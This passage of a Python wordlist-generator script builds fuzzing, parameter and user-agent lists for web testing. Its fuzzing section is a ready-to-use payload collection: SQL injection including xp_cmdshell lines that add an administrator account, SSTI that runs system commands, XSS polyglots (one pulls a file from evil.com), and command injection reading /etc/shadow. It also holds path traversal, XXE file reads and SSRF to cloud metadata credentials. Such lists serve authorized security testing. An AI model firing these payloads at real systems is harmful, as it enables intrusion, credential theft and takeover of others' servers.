        "@(7*7)",
        "{{= 7*7 }}",
        "<%= 7*7 %>",
        "<< 7*7 >>",
        "{{= 7*7 }}",
        "{{7*7}}",
    ]
    items.extend(ssti_more)

    # Header injection / HPP
    hpp = [
        "id=1&id=2", "id=1&id=2&id=3",
        "page=1&page=2", "page=1&page=2&page=3",
        "user=admin&user=root", "user=admin&user=root&user=test",
        "debug=true&debug=false",
        "admin=true&admin=false",
        "test=1&test=2&test=3&test=4&test=5",
        "a=1&a=2&a=3&a=4&a=5&a=6&a=7&a=8&a=9&a=10",
        "x=x&x=x&x=x&x=x&x=x",
    ]
    items.extend(hpp)

    # Server-Side Template Injection - Java/other
    ssti_java = [
        "${7*7}",
        "${\"test\".toUpperCase()}",
        "${class.forName('java.lang.Runtime').getMethod('exec', class.forName('java.lang.String')).invoke(class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null), 'id')}",
        "${request.getAttribute('test')}",
        "${session.getAttribute('test')}",
        "${application.getAttribute('test')}",
        "${'a'..'z'}",
        "#{7*7}",
        "${@java.lang.Runtime@getRuntime().exec('id')}",
        "${new java.lang.String('test')}",
        "{{= 7*7 }}",
        "{{= 7*'7' }}",
        "{{= ''.__class__.__mro__[2].__subclasses__() }}",
    ]
    items.extend(ssti_java)

    # Generic generative SQLi with various DB syntax
    sqli_comments = ["--", "#", "/*", "/*!", "-- -", " --+"]
    sqli_conds_or = ["1=1", "'1'='1", '"1"="1', "1=2", "'1'='2'"]
    for cmt in sqli_comments:
        for cond in sqli_conds_or:
            items.append(f"' OR {cond} {cmt}")
            items.append(f"' OR 1=1 AND {cond} {cmt}")

    # OR/AND based injection with various combinations
    for i in range(1, 20):
        items.append(f"' UNION SELECT {'NULL,' * (i-1)}NULL--")
        items.append(f"' UNION SELECT {'NULL,' * (i-1)}NULL#")
        items.append(f"1 UNION SELECT {'NULL,' * (i-1)}NULL--")
        items.append(f"1 UNION SELECT {'NULL,' * (i-1)}NULL#")

    # More MSSQL specific
    mssql = [
        "'; EXEC xp_cmdshell('dir .');--",
        "'; EXEC xp_cmdshell('whoami');--",
        "'; EXEC xp_cmdshell('net user /add hacker pass');--",
        "'; EXEC xp_cmdshell('net localgroup Administrators hacker /add');--",
        "'; EXEC sp_configure 'show advanced options', 1;--",
        "'; EXEC sp_configure 'xp_cmdshell', 1;--",
        "1; EXEC xp_cmdshell('whoami')",
        "1'; EXEC xp_cmdshell('whoami')--",
        "1\"; EXEC xp_cmdshell('whoami')--",
        "1; SELECT * FROM OPENROWSET('SQLOLEDB','Server=(local);TRUSTED_CONNECTION=yes;','set fmtonly off exec master.dbo.xp_cmdshell ''dir''')",
    ]
    items.extend(mssql)

    # Oracle specific
    oracle = [
        "' UNION SELECT NULL FROM DUAL--",
        "' UNION SELECT NULL,NULL FROM DUAL--",
        "' UNION SELECT NULL,NULL,NULL FROM DUAL--",
        "1' UNION SELECT NULL FROM DUAL--",
        "1' UNION SELECT NULL,NULL FROM DUAL--",
        "1' UNION SELECT NULL,NULL,NULL FROM DUAL--",
        "' AND 1=1 UNION SELECT NULL,NULL FROM DUAL--",
        "' AND 1=2 UNION SELECT NULL,NULL FROM DUAL--",
        "' OR 1=1 UNION SELECT NULL,NULL FROM DUAL--",
        "'; EXECUTE IMMEDIATE 'SELECT 1 FROM DUAL';--",
        "1' AND 1=2 UNION SELECT banner,NULL FROM v$version--",
        "' UNION SELECT table_name,NULL FROM all_tables--",
        "' UNION SELECT column_name,NULL FROM all_tab_columns--",
    ]
    items.extend(oracle)

    # PostgreSQL specific
    pgsql = [
        "'; SELECT CAST('test' AS INTEGER);--",
        "1; SELECT CAST('test' AS INTEGER)",
        "' UNION SELECT CAST('test' AS INTEGER)--",
        "1' UNION SELECT CAST('test' AS INTEGER)--",
        "'; CREATE TABLE test_pwn(id INT);--",
        "'; DROP TABLE test_pwn;--",
        "1; SELECT pg_sleep(5)",
        "1; SELECT pg_sleep(10)",
        "1'; SELECT pg_sleep(5)--",
        "1\"; SELECT pg_sleep(5)--",
        "1; SELECT * FROM pg_sleep(5)",
        "1; SELECT * FROM pg_sleep(10)",
        "' UNION SELECT NULL::text, NULL::text--",
        "'; SELECT lo_import('/etc/passwd');--",
    ]
    items.extend(pgsql)

    # XSS with various encodings and contexts
    xss_contexts = []
    xss_payloads_inner = ["alert(1)", "confirm(1)", "prompt(1)"]
    xss_tags = ["script", "img", "svg", "body", "div", "input", "textarea", "select", "details", "marquee"]
    for tag in xss_tags:
        for pl in xss_payloads_inner:
            xss_contexts.append(f"<{tag} onload={pl}>")
            xss_contexts.append(f"<{tag} onfocus={pl}>")
            xss_contexts.append(f"<{tag} onerror={pl}>")
    items.extend(xss_contexts)

    # XSS polyglots
    xss_poly = [
        "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg oNloAd=alert(1)//>\\x3e",
        "\"'';!--\"<XSS>=&{()}",
        "<SCRIPT>/*#@&$(@*&$(%*@$(%*#@(%*$(%*@(#(%*#@(#%*$(%*#@(%*+))'\\\"\\'\"\\\"'))</SCRIPT>",
        "<><!--><img src=x onerror=alert(1)>-->",
        "<SCR\\tIPT>alert(1)</SCR\\tIPT>",
        "<SCR\\nIPT>alert(1)</SCR\\nIPT>",
        "<IMG SRC=\"jav\tascript:alert(1)\">",
        "<IMG SRC=\"jav&#x09;ascript:alert(1)\">",
        "<IMG SRC=\"jav&#x0A;ascript:alert(1)\">",
        "<IMG SRC=\"jav&#x0D;ascript:alert(1)\">",
        "\\x3Cscript\\x3Ealert(1)\\x3C/script\\x3E",
        "\\u003Cscript\\u003Ealert(1)\\u003C/script\\u003E",
        "<<SCRIPT>alert(1);//<</SCRIPT>",
        "<IMG STYLE=\"x:expr/*XSS*/ession(alert('XSS'))\">",
        "<STYLE>@im\\port'\\ja\\vasc\\ript:alert(\"XSS\")';</STYLE>",
        "<STYLE>BODY{-moz-binding:url(\"http://evil.com/xss.xml#xss\")}</STYLE>",
    ]
    items.extend(xss_poly)

    # Command injection variations
    cmd_chars = [";", "|", "`", "$(", "&", "&&", "||"]
    cmd_payloads = []
    cmd_targets = ["id", "whoami", "hostname", "uname -a", "cat /etc/passwd",
                   "cat /etc/shadow", "ls -la", "pwd", "date", "env"]
    for cc in cmd_chars:
        for ct in cmd_targets:
            cmd_payloads.append(f"{cc}{ct}")
            cmd_payloads.append(f"echo test{cc}{ct}")
            cmd_payloads.append(f"1{cc}{ct}")
    items.extend(cmd_payloads)

    # Path traversal with Unicode, double encoding, etc
    pt_more = []
    for depth in [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]:
        dotdots = "../" * depth
        pt_more.append(f"{dotdots}etc/passwd")
        pt_more.append(f"{dotdots}etc/shadow")
        pt_more.append(f"{dotdots}etc/hosts")
        pt_more.append(f"{dotdots}proc/self/environ")
        pt_more.append(f"{dotdots}proc/self/cmdline")
        # Windows style
        bddotdots = "..\\" * depth
        pt_more.append(f"{bddotdots}windows\\win.ini")
        pt_more.append(f"{bddotdots}boot.ini")
        pt_more.append(f"{bddotdots}windows\\system32\\config\\sam")
    items.extend(pt_more)

    # More format string
    for i in [1, 2, 3, 4, 5, 6, 7, 8, 9, 10]:
        items.append("".join(f"%{j}$x" for j in range(1, i+1)))
        items.append("".join(f"%{j}$s" for j in range(1, i+1)))
        items.append("".join(f"%{j}$n" for j in range(1, i+1)))

    # XXE variations
    xxe_more = []
    for protocol in ["file://", "php://filter/read=convert.base64-encode/resource=",
                     "compress.zlib://", "phar://", "expect://"]:
        xxe_more.append(f'<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "{protocol}/etc/passwd">]><root>&xxe;</root>')
        xxe_more.append(f'<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "{protocol}/etc/shadow">]><root>&xxe;</root>')
    items.extend(xxe_more)

    # SSRF variations
    ssrf_variants = []
    ssrf_targets = [
        ("127.0.0.1", [80, 443, 22, 3306, 6379, 8080, 3000, 5000, 8000, 9200]),
        ("localhost", [80, 443, 8080, 3000, 5000, 8000]),
        ("0.0.0.0", [80, 8080]),
        ("[::1]", [80, 8080, 443]),
    ]
    for host, ports in ssrf_targets:
        for port in ports:
            ssrf_variants.append(f"http://{host}:{port}")
            ssrf_variants.append(f"https://{host}:{port}")
    # AWS metadata
    aws_paths = [
        "latest/meta-data/", "latest/user-data/",
        "latest/meta-data/iam/security-credentials/",
        "latest/meta-data/iam/security-credentials/admin",
        "latest/meta-data/public-ipv4", "latest/meta-data/local-ipv4",
        "latest/meta-data/hostname", "latest/meta-data/instance-id",
        "latest/meta-data/ami-id", "latest/meta-data/public-hostname",
        "latest/meta-data/local-hostname",
    ]
    for ap in aws_paths:
        ssrf_variants.append(f"http://169.254.169.254/{ap}")
    items.extend(ssrf_variants)

    # HTTP method override
    methods = ["GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS",
               "CONNECT", "TRACE", "PROPFIND", "PROPPATCH", "MKCOL",
               "COPY", "MOVE", "LOCK", "UNLOCK", "PURGE", "REBIND",
               "UNBIND", "ACL", "REPORT", "SEARCH", "MKCALENDAR",
               "ORDERPATCH", "LINK", "UNLINK", "VIEW", "MERGE",
               "BASELINE-CONTROL", "CHECKIN", "CHECKOUT", "LABEL",
               "UPDATE", "SUBSCRIBE", "UNSUBSCRIBE", "NOTIFY",
               "POLL", "PRI", "SOURCE", "BIND", "MKREDIRECTREF",
               "UPDATE", "RENDER", "TEXTSEARCH", "SEARCH",
               "_ADMIN", "_TRANSACTION", "MOVE", "XDOCUMENT",
               "PUT", "APPEND", "MKREDIRECTREF", "UPDATEREDIRECTREF",
               "MKWORKSPACE", "MKACTIVITY", "MKREDIRECTREF",
               "MKREDIRECTREF", "VERSION-CONTROL", "BASELINE-CONTROL",
               "CHECKIN", "CHECKOUT", "UNCHECKOUT", "REPORT",
               "UPDATE", "MERGE", "MKWORKSPACE", "MKACTIVITY",
               "MKREDIRECTREF", "UPDATEREDIRECTREF",
               "LABEL", "MKREDIRECTREF", "VERSION-CONTROL",
               "REPORT", "CHECKIN", "CHECKOUT", "UNCHECKOUT",
               "UPDATE", "MERGE", "MKWORKSPACE", "MKACTIVITY",
               "MKREDIRECTREF", "UPDATEREDIRECTREF",
               "ACL", "BASELINE-CONTROL", "BIND", "CHECKIN",
               "CHECKOUT", "CONNECT", "COPY", "DELETE", "GET",
               "HEAD", "LINK", "LOCK", "MERGE", "MKACTIVITY",
               "MKCALENDAR", "MKCOL", "MKREDIRECTREF", "MKWORKSPACE",
               "MOVE", "NOTIFY", "OPTIONS", "ORDERPATCH", "PATCH",
               "POLL", "POST", "PROPFIND", "PROPPATCH", "PUT",
               "REBIND", "REPORT", "SEARCH", "SOURCE", "SUBSCRIBE",
               "TRACE", "UNBIND", "UNCHECKOUT", "UNLINK",
               "UNLOCK", "UNSUBSCRIBE", "UPDATE", "UPGRADE",
               "VERSION-CONTROL", "VIEW", "X-MS-ENUMATTS",
    ]
    items.extend(methods)

    return items


# ──────────────────────────────────────────────
# 6. PARAMETERS  (300+)
# ──────────────────────────────────────────────
def gen_parameters():
    items = []

    # Core common parameters
    core_params = [
        "id", "page", "file", "path", "dir", "cmd", "exec", "command",
        "search", "q", "query", "s", "url", "redirect", "return",
        "next", "prev", "lang", "language", "debug", "test",
        "action", "do", "func", "function", "option", "view",
        "template", "include", "require", "load", "read",
        "download", "upload", "submit", "admin", "config",
        "setup", "install", "update", "delete", "remove",
        "edit", "create", "add", "user", "pass", "username",
        "password", "email", "token", "key", "api_key", "secret",
        "auth", "session", "PHPSESSID", "JSESSIONID", "ASPSESSIONID",
        "_controller", "_route", "_module", "_action",
        "type", "format", "callback", "data", "value", "name",
        "p", "offset", "limit", "order", "sort", "filter",
        "scope", "status", "mode", "role", "permission",
        "ref", "href", "src", "pid", "uid", "gid",
        "cat", "tag", "slug", "domain", "host", "port",
        "proto", "scheme", "method", "target", "output",
        "source", "dst", "msg", "text", "code", "ret",
        "ajax", "class", "id[]", "ids[]", "check",
        "selected", "disabled", "hidden", "readonly",
        "required", "placeholder", "pattern", "min", "max",
        "step", "multiple", "autofocus", "autocomplete",
        "enctype", "accept", "capture", "crossorigin",
        "integrity", "nonce", "samesite", "secure",
        "httponly", "domain", "path", "expires",
        "max-age", "samesite", "strict", "lax", "none",
        "X-Forwarded-For", "X-Forwarded-Host", "X-Forwarded-Proto",
        "X-Real-IP", "X-Original-URL", "X-Rewrite-URL",
        "CF-Connecting-IP", "True-Client-IP",
        "X-HTTP-Method-Override", "X-HTTP-Method",
        "Content-Type", "Content-Length", "Accept",
        "Accept-Language", "Accept-Encoding", "Origin",
        "Referer", "User-Agent", "Cookie", "Authorization",
        "X-CSRF-Token", "X-Requested-With",
        "Access-Control-Allow-Origin", "Access-Control-Allow-Methods",
    ]
    items.extend(core_params)

    # Numbered parameter variations
    param_base = ["id", "page", "file", "user", "item", "cat", "tag",
                  "order", "limit", "offset", "step", "type", "mode",
                  "opt", "val", "key", "idx", "num", "cnt"]
    for base in param_base:
        for i in [0, 1, 2, 3]:
            items.append(f"{base}{i}")

    # Framework-specific parameters
    framework_params = [
        "_method", "_token", "_csrf", "_csrf_token",
        "csrf_token", "csrfmiddlewaretoken",
        "authenticity_token", "__RequestVerificationToken",
        "XSRF-TOKEN", "xsrf-token",
        "controller", "action", "route", "module",
        "component", "template", "layout",
        "partial", "render", "render_to", "format",
        "locale", "timezone", "tz", "date", "time",
        "nested[]", "resources[]", "ids",
        "commit", "utf8", "authenticity_token",
        "remember_me", "remember-me",
        "agree", "terms", "newsletter",
        "g-recaptcha-response", "h-captcha-response",
        "cf-turnstile-response",
        "redirect_uri", "redirect-url",
        "response_type", "grant_type", "client_id",
        "client_secret", "scope", "state",
        "access_token", "refresh_token", "id_token",
        "code", "error", "error_description",
        "page_id", "post_id", "product_id",
        "category_id", "tag_id", "author_id",
        "s", "w", "h", "d", "r", "z",
    ]
    items.extend(framework_params)

    # Login/Auth parameters
    auth_params = [
        "login", "log", "user_login", "user_email",
        "user_pass", "pwd", "passwd", "password_again",
        "password_confirmation", "password_confirm",
        "new_password", "old_password", "current_password",
        "signin", "sign-in", "sign_up", "signup",
        "register", "registration", "first_name",
        "last_name", "full_name", "display_name",
        "nickname", "description", "bio", "about",
        "avatar", "profile_pic", "profile_picture",
        "website", "url", "homepage",
        "twitter", "facebook", "instagram", "linkedin",
        "role", "roles", "capabilities",
        "user_level", "user_nicename",
        "user_registered", "user_status",
        "user_activation_key",
    ]
    items.extend(auth_params)

    # File/Upload parameters
    upload_params = [
        "file", "files", "upload", "uploads",
        "filename", "file_name", "filepath", "file_path",
        "image", "img", "photo", "picture", "pic",
        "document", "doc", "pdf", "attachment",
        "resume", "cv", "thumbnail",
        "file_type", "mime_type", "file_size",
        "file_content", "file_data", "file_binary",
        "MAX_FILE_SIZE", "UPLOAD_IDENTIFIER",
    ]
    items.extend(upload_params)

    # Search/Pagination parameters
    search_params = [
        "search", "q", "query", "term", "keyword",
        "keywords", "phrase", "text", "str",
        "like", "similar", "contains",
        "page", "p", "page_number", "pageno",
        "per_page", "perpage", "results",
        "results_per_page", "show", "display",
        "start", "end", "from", "to",
        "first", "last", "previous", "next",
        "since", "until", "before", "after",
        "older_than", "newer_than",
    ]
    items.extend(search_params)

    return items


# ──────────────────────────────────────────────
# 7. USER-AGENTS  (100+)
# ──────────────────────────────────────────────
def gen_user_agents():
    items = []

    # Chrome versions - Windows
    for v in range(115, 126):
        items.append(f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36")
    # Chrome versions - Mac
    for v in range(115, 126):
        items.append(f"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36")
    # Chrome versions - Linux
    for v in range(115, 126):
        items.append(f"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36")

    # Firefox versions - Windows
    for v in range(115, 126):
        items.append(f"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:{v}.0) Gecko/20100101 Firefox/{v}.0")
    # Firefox versions - Mac
    for v in range(115, 126):
        items.append(f"Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:{v}.0) Gecko/20100101 Firefox/{v}.0")
    # Firefox versions - Linux
    for v in range(115, 126):
        items.append(f"Mozilla/5.0 (X11; Linux x86_64; rv:{v}.0) Gecko/20100101 Firefox/{v}.0")

    # Safari versions - Mac
    for v in ["16.6", "17.0", "17.1", "17.2", "17.3", "17.4", "17.5", "18.0", "18.1", "18.2"]:
        items.append(f"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{v} Safari/605.1.15")

    # Edge versions - Windows
    for v in range(115, 126):
        items.append(f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36 Edg/{v}.0.0.0")

    # Internet Explorer
    ie_versions = [
        "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; WOW64; Trident/6.0)",
        "Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 6.1; Trident/5.0)",
        "Mozilla/5.0 (Windows NT 10.0; Trident/7.0; rv:11.0) like Gecko",
        "Mozilla/5.0 (compatible; MSIE 8.0; Windows NT 6.0; Trident/4.0)",
        "Mozilla/5.0 (compatible; MSIE 7.0; Windows NT 6.0)",
    ]
    items.extend(ie_versions)

    # Mobile - Android
    devices_android = [
        ("SM-S908B", "13"), ("Pixel 7", "13"), ("Pixel 8", "14"),
        ("SM-G998B", "12"), ("SM-G996B", "11"), ("SM-G991B", "12"),
        ("Pixel 6", "12"), ("OnePlus 9", "11"), ("OnePlus 10", "12"),
        ("Xiaomi Mi 11", "11"), ("Xiaomi Mi 12", "12"),
        ("OPPO Find X5", "12"), ("Vivo X80", "12"),
    ]
    for dev, android_ver in devices_android:
        for cv in range(118, 125):
            items.append(f"Mozilla/5.0 (Linux; Android {android_ver}; {dev}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{cv}.0.0.0 Mobile Safari/537.36")

    # Mobile - iPhone
    ios_versions = ["16_6", "17_0", "17_1", "17_2", "17_3", "17_4", "17_5", "18_0", "18_1"]
    for ios in ios_versions:
        v = ios.replace("_", ".")
        items.append(f"Mozilla/5.0 (iPhone; CPU iPhone OS {ios} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{v} Mobile/15E148 Safari/604.1")

    # Mobile - iPad
    for ios in ["16_6", "17_0", "17_1", "17_2", "17_3", "17_4", "17_5", "18_0"]:
        v = ios.replace("_", ".")
        items.append(f"Mozilla/5.0 (iPad; CPU OS {ios} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{v} Mobile/15E148 Safari/604.1")

    # Bots
    bots = [
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (Linux; Android 6.0.1; Nexus 5X Build/MMB29P) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.6367.91 Mobile Safari/537.36 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0 (compatible; Bingbot/2.0; +http://www.bing.com/bingbot.htm)",
        "Mozilla/5.0 (compatible; DuckDuckBot-Https/1.1; https://duckduckgo.com/duckduckbot)",
        "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)",
        "Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
        "Mozilla/5.0 (compatible; Yahoo! Slurp; http://help.yahoo.com/help/us/ysearch/slurp)",
        "Mozilla/5.0 (compatible; SemrushBot/7~bl; +http://www.semrush.com/bot.html)",
        "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)",
        "Mozilla/5.0 (compatible; MJ12bot/v1.4.8; http://mj12bot.com/)",
        "Mozilla/5.0 (compatible; DotBot/1.2; +https://opensiteexplorer.org/dotbot; +https://moz.com/help/guides/search-overview/crawl-stats)",
        "Mozilla/5.0 (compatible; SISTRIX Crawler; http://crawler.sistrix.net/)",
        "Mozilla/5.0 (compatible; SeznamBot/3.2; +https://napoveda.seznam.cz/en/seznambot-intro/)",
        "Mozilla/5.0 (compatible; exabot/3.0; +http://www.exabot.com/go/robot)",
        "Mozilla/5.0 (compatible; researchscan; +http://researchscan.comsys.rwth-aachen.de)",
    ]
    items.extend(bots)

    # Tools / Libraries
    tool_uas = [
        "curl/8.4.0", "curl/8.1.2", "curl/7.88.1", "curl/7.79.1",
        "Wget/1.21.4", "Wget/1.20.3", "Wget/1.19.5",
        "python-requests/2.31.0", "python-requests/2.28.2",
        "python-requests/2.27.1", "python-requests/2.25.1",
        "Go-http-client/2.0", "Go-http-client/1.1",
        "Go-http-client/1.0",
        "Ruby", "Python/3.11", "Python/3.10", "Python/3.9",
        "Java/17.0", "Java/11.0", "Java/1.8.0",
        "libwww-perl/6.61",
        "HTTPie/3.2.1",
        "PostmanRuntime/7.33.0",
        "axios/1.6.2",
        "node-fetch/3.3.2",
        "AHC/2.1", "AsyncHttpClient/2.12.3",
        "OkHttp/4.12.0", "OkHttp/3.14.9",
        "Dalvik/2.1.0 (Linux; U; Android 13; SM-S908B Build/TP1A.220624.014)",
        "Dalvik/2.1.0 (Linux; U; Android 14; Pixel 8 Build/UP1A.231005.007)",
    ]
    items.extend(tool_uas)

    # Opera
    for v in range(100, 110):
        items.append(f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 OPR/{v}.0.0.0")
        items.append(f"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 OPR/{v}.0.0.0")

    return items


# ──────────────────────────────────────────────
# MAIN
# ──────────────────────────────────────────────
def main():
    print("Generating large wordlists...\n")

    print("Passwords...")
    write_list("passwords/common.txt", gen_passwords())

    print("Usernames...")
    write_list("usernames/common.txt", gen_usernames())

    print("Directories...")
    write_list("directories/common.txt", gen_directories())

    print("Subdomains...")
    write_list("subdomains/common.txt", gen_subdomains())

    print("Fuzzing...")
    write_list("fuzzing/common.txt", gen_fuzzing())

    print("Parameters...")
    write_list("parameters/common.txt", gen_parameters())

    print("User-Agents...")
    write_list("user-agents/common.txt", gen_user_agents())

    print("\nDone! All wordlists generated.")


if __name__ == "__main__":
    main()
